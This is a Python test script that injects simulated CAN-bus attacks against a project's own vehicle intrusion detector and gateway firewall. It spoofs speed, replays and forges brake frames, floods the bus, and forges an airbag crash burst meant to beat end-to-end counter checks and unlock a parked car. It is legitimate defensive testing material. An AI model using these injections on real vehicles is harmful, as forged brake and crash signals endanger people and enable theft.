#!/usr/bin/env python3
"""Attack injector for testing zgw-ids and the gateway firewall.

Run the vehicle simulator at the same time (host/replay/zgw_replay.py sim), then:

    zgw_attack.py spoof-speed           naive spoofing of 0x200 (wrong checksum)   -> E2E
    zgw_attack.py spoof-speed --smart   correct checksum, own counter, extra rate  -> RATE / E2E
    zgw_attack.py fake-crash            "crash" from the airbag unit to open a parked car:
                                        valid checksum, bursts of consecutive counters
                                        (beats the E2E check) -> refused by the BCM's
                                        plausibility check -> PLAUSIBILITY
    zgw_attack.py replay                re-send one captured brake frame           -> E2E (counter)
    zgw_attack.py flood                 highest-priority id 0x000 at full speed    -> FLOOD
    zgw_attack.py unknown               diagnostic requests on the chassis bus     -> UNKNOWN_ID
    zgw_attack.py hu-brake              compromised head unit sends brake frames   -> FIREWALL

For authorised testing of this project's own virtual network only.
"""
from __future__ import annotations

import argparse
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from zgw.dbc import Database, e2e_protect  # noqa: E402
from zgw.target import DBC_PATH, target_ip  # noqa: E402
from zgw.wire import BUS_CHASSIS, BUS_COMFORT, Frame, Sender  # noqa: E402


def periodic(sender: Sender, make, rate_hz: float, duration: float, burst: int = 1) -> None:
    period = 1.0 / rate_hz
    t0 = time.monotonic()
    i = 0
    while time.monotonic() - t0 < duration:
        sender.send([make(i * burst + k) for k in range(burst)])
        i += 1
        delay = t0 + i * period - time.monotonic()
        if delay > 0:
            time.sleep(delay)


def main() -> None:
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("scenario", choices=["spoof-speed", "replay", "flood", "unknown", "hu-brake",
                                          "fake-crash"])
    p.add_argument("--target")
    p.add_argument("--duration", type=float, default=5.0, help="seconds (default 5)")
    p.add_argument("--smart", action="store_true", help="attacker knows the E2E scheme")
    p.add_argument("--speed", type=float, default=250.0, help="spoofed vehicle speed km/h")
    args = p.parse_args()

    db = Database(DBC_PATH)
    s = Sender(args.target or target_ip())
    print(f"attack '{args.scenario}' -> {s.addr[0]} for {args.duration:.0f} s")

    if args.scenario == "spoof-speed":
        msg = db["ECM_Vehicle"]

        def make(i: int) -> Frame:
            data = msg.encode({"VehicleSpeed": args.speed, "EngineRPM": 3000, "Gear": 6})
            if args.smart:
                data = e2e_protect(0x200, data, i)  # valid checksum, own counter
            return Frame(0x200, data, bus=BUS_CHASSIS)

        periodic(s, make, rate_hz=50, duration=args.duration)

    elif args.scenario == "replay":
        frame = Frame(0x100, e2e_protect(0x100, db["ESC_Brake"].encode(
            {"BrakePressure": 150, "BrakePedal": 1}), counter=7), bus=BUS_CHASSIS)
        periodic(s, lambda i: frame, rate_hz=100, duration=args.duration)

    elif args.scenario == "flood":
        periodic(s, lambda i: Frame(0x000, bytes(8), bus=BUS_CHASSIS),
                 rate_hz=200, duration=args.duration, burst=32)  # ~6400 fps

    elif args.scenario == "unknown":
        periodic(s, lambda i: Frame(0x7DF, bytes([0x02, 0x10, 0x03]), bus=BUS_CHASSIS),
                 rate_hz=10, duration=args.duration)

    elif args.scenario == "fake-crash":
        msg = db["SRS_Crash"]
        data = msg.encode({"CrashDetected": 1, "CrashType": 1})
        # 4 frames per burst with counters k, k+1, k+2, k+3: inside a burst the
        # alive counter advances by exactly one, as the receiver expects
        periodic(s, lambda i: Frame(0x050, e2e_protect(0x050, data, i), bus=BUS_CHASSIS),
                 rate_hz=50, duration=args.duration, burst=4)

    elif args.scenario == "hu-brake":
        msg = db["ESC_Brake"]
        periodic(s, lambda i: Frame(0x100, e2e_protect(0x100, msg.encode(
            {"BrakePressure": 200, "BrakePedal": 1}), i), bus=BUS_COMFORT),
                 rate_hz=100, duration=args.duration)

    print(f"sent {s.sent} frames")


if __name__ == "__main__":
    main()
